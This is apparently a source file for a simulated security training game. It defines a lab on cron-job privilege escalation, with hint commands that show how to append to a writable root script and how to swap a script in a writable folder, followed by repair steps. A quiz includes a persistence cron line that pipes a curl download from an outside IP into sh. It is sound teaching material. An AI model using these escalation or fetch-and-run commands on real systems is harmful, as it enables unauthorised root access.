/* World 3, Mission 6: Clockwork (medium lab): cron jobs */
(() => {
  const H = CQ.halcyon, f = H.file, JOB = '/opt/cleanup/cleanup.sh', DIR = '/opt/stats', STAT = DIR + '/stats.sh';
  const w = (h, p) => CQ.labfs.can(h, 'mia', p, 2);
  CQ.addMission({
    id: 'w3-m6', world: 3, code: 'M6', level: 'Medium lab', title: 'Clockwork', xp: 320, minutes: 45,
    briefing: { from: 'Ops Lead Sam', lines: [
      'You built a timed job yourself. Administrators love them, and so do attackers: [[cron]] runs without anybody watching, often as root.',
      'hf-web-02 cleans itself every minute. The question is always the same: who can change what root runs?',
      'Find two ways to become root through the clock. The second one is sneaky. Then close both.',
      'Patience is part of the job. In this [[simulation]], `sleep 60` makes a minute pass in a moment.'
    ] },
    steps: [
      { type: 'lab', title: 'Wait for the clock', intro: 'You are mia, a web designer without special rights on hf-web-02.',
        lab: { scope: ['10.20.0.0/24'], start: { host: 'web', user: 'mia' },
          hosts: { web: H.server('hf-web-02', '10.20.0.42', { users: { mia: { uid: 1040, password: 'blue-forklift-2', groups: ['web'] }, analyst: H.analyst({ sudo: true, password: 'quay-orange-81' }) },
            files: [
              f('/etc/crontab', 'SHELL=/bin/sh\n# m h dom mon dow user  command\n* * * * * root ' + JOB + '\n* * * * * root ' + STAT + '\n0 3 * * * root /usr/sbin/logrotate\n'),
              f(JOB, '#!/bin/sh\n# deletes old temporary files\nrm -f /tmp/*.old\n', 'root', '775', 'web'), { path: '/opt/cleanup', dir: true, mode: '755' },
              f(STAT, '#!/bin/sh\n# counts orders\nwc -l /srv/orders.txt > /var/www/stats.txt\n', 'root', '755', 'root'), { path: DIR, dir: true, owner: 'root', group: 'web', mode: '775' }, f('/srv/orders.txt', '1\n2\n3\n', 'root', '600'), { path: '/var/www', dir: true },
              f('/root/flag1.txt', 'FLAG 1: CQ{root_reads_my_script}\n', 'root', '600'), f('/root/flag2.txt', 'FLAG 2: CQ{the_folder_was_open}\n', 'root', '600'), { path: '/root', dir: true, mode: '700' }
            ] }) },
          objectives: [
            { title: 'Read the timetable', text: 'How often does root run ' + JOB + '? Answer with the five signs at the start of the line.', learn: '/etc/crontab is readable for everybody. The five fields: minute, hour, day, month, weekday. `0 3 * * *` means at 3:00 every night.', answers: ['* * * * *'],
              why: 'Five stars: every minute of every day. Good for an attacker: no long waiting.', hints: ['Print the file.', '`cat /etc/crontab`'] },
            { title: 'Whose script is it?', text: 'Look at the rights of ' + JOB + '. Because of which GROUP may you change it?', learn: 'Compare `ls -l` of the script with your own groups from `id`.', answers: ['web'],
              why: 'The group web has w, and mia is in the group web. A designer may edit what root runs every minute.', hints: ['ls -l on the script, then id.', '`ls -l ' + JOB + '` then `id`'] },
            { title: 'Give root a task', text: 'Add a line to the script so that root copies /root/flag1.txt to a place where you can read it. Wait one minute. Submit FLAG 1.', learn: '`echo "COMMAND" >> FILE` adds a line at the end. root owns the copy, so add a `chmod 644` for it as well. /tmp is a good place. Then `sleep 60`.', flag: true, answers: ['CQ{root_reads_my_script}'],
              why: 'root did the work for you, on time and without asking. A real attacker would let root create a SUID shell instead.', hints: ['Two commands joined with ; or two lines: cp /root/flag1.txt /tmp/f1 and chmod 644 /tmp/f1.', '`echo "cp /root/flag1.txt /tmp/f1; chmod 644 /tmp/f1" >> ' + JOB + '` then `sleep 60` then `cat /tmp/f1`'] },
            { title: 'The sneaky way', text: 'The second script, ' + STAT + ', is protected: you may not change it. Still, get FLAG 2 (/root/flag2.txt) through it.', learn: 'Look at the FOLDER (`ls -ld ' + DIR + '`). The w right on a folder means: you may remove, rename and create files in it, also files that belong to root. You cannot change the file, but you can put another one in its place.', flag: true, answers: ['CQ{the_folder_was_open}'],
              why: 'The lock was on the book, not on the shelf. cron only knows the name of the file, not whose it is. Always check the folder, and every folder above it.', hints: ['Rename the script with mv, write your own with the same name, make it runnable, wait.', '`mv ' + STAT + ' ' + STAT + '.bak` then `echo "cp /root/flag2.txt /tmp/f2; chmod 644 /tmp/f2" > ' + STAT + '` then `chmod 755 ' + STAT + '` then `sleep 60` then `cat /tmp/f2`'] },
            { title: 'Lock the shelf too', text: 'As analyst, close both ways: mia must not be able to change either script or put another file in its place. Put the original stats.sh back, and remove the line you added to cleanup.sh. Both jobs must still run.', learn: '`su analyst`, password quay-orange-81. Think of three things: the rights of the files, the rights and group of the folders, and the content.', reply: ['quay-orange-81'],
              check: net => { const h = net.hosts.web, a = h.fs[JOB], b = h.fs[STAT]; if (!a || !b) return 'One of the scripts is missing: the job would fail.'; if (w(h, JOB) || w(h, '/opt/cleanup')) return 'mia can still change or replace cleanup.sh.'; if (w(h, DIR)) return 'mia can still replace files in ' + DIR + '. Look at the rights of the folder.'; if (w(h, STAT) || b.owner !== 'root') return 'stats.sh does not belong to root, or mia can change it. Is it still your fake?'; if (/flag/.test(a.text + b.text)) return 'Your added commands are still inside the scripts.'; if (!/rm -f \/tmp/.test(a.text)) return 'The original content of cleanup.sh is gone. Press Reset machines.'; if (!/orders\.txt/.test(b.text)) return 'stats.sh does not count orders any more. Put the original back.'; return (a.mode.slice(-3)[0] & 1) && (b.mode.slice(-3)[0] & 1) ? '' : 'A script is no longer runnable.'; },
              solve: [['web', "sed -i '/flag1/d' " + JOB], ['web', 'chmod 755 ' + JOB], ['web', 'printf "#!/bin/sh\\n# counts orders\\nwc -l /srv/orders.txt > /var/www/stats.txt\\n" > ' + STAT], ['web', 'chown root:root ' + STAT + ' ' + DIR], ['web', 'chmod 755 ' + STAT + ' ' + DIR]],
              why: 'root now runs only files that only root can change, in folders that only root can change.', hints: ['cleanup.sh: delete your line (sed or nano), chmod 755. stats: chmod 755 for the folder, then move the .bak file back over the fake.', "`su analyst` then `sudo sed -i '/flag1/d' " + JOB + '` then `sudo chmod 755 ' + JOB + ' ' + DIR + '` then `sudo mv ' + STAT + '.bak ' + STAT + '`'] },
            { title: 'Watch the watchers', text: 'Prove that it is closed: change back to mia and try to write to both places. What is the error message at the end of the line?', learn: 'Always repeat the attack after the repair. `exit` leaves the shell of analyst.', answers: ['Permission denied', 'denied'], mayFail: true,
              why: '"Permission denied" is the most beautiful message for a defender.', hints: ['Try the same echo as before.', '`exit` then `echo test >> ' + JOB + '` then `touch ' + DIR + '/x`'] }
          ] } },
      { type: 'choice', title: 'Timed traps', intro: 'Attackers use cron to stay on a machine. This is called [[persistence]].', questions: [
        { q: 'You are searching a hacked server. Which line in a crontab worries you most?', options: [
          { text: '30 2 * * 0 root /usr/bin/apt-get -y upgrade', why: 'Normal: updates every Sunday night.' }, { text: '*/10 * * * * www-data curl -s http://203.0.113.88/u | sh', correct: true, why: 'Correct. Every ten minutes it loads commands from a stranger and runs them. Even if you delete everything else, it comes back.' }, { text: '17 * * * * root cd / && run-parts --report /etc/cron.hourly', why: 'Normal: a standard line of many Linux systems.' }] },
        { q: 'Where else would you look for things that start by themselves?', options: [
          { text: 'In the Downloads folder of every user.', why: 'Files there do nothing until somebody starts them.' }, { text: 'Only in /etc/crontab, because Linux has only this one place.', why: 'No. There are many more places.' }, { text: 'Own crontabs of users, systemd timers and services, and login files like .bashrc.', correct: true, why: 'Correct. Add SSH keys to the list: you will check them in the next mission.' }] }
      ], hints: ['Which job runs code that somebody else can change at any time?', 'What runs at the start, at login, or by the clock?'] }
    ],
    real: { guide: 'wsl', text: 'Look at your own Linux: `cat /etc/crontab`, `ls /etc/cron.d` and `systemctl list-timers`. For each job of root ask: who can change this file, and this folder?' },
    debrief: { defended: ['Two root jobs can only be changed by root again.'], learned: ['Ask for every timed job: who may change the file, and who may change the folder?', 'w on a folder = replace any file in it.', 'After a repair, repeat the attack.', 'Cron is a favourite place for attackers to hide and come back.'] }
  });
})();
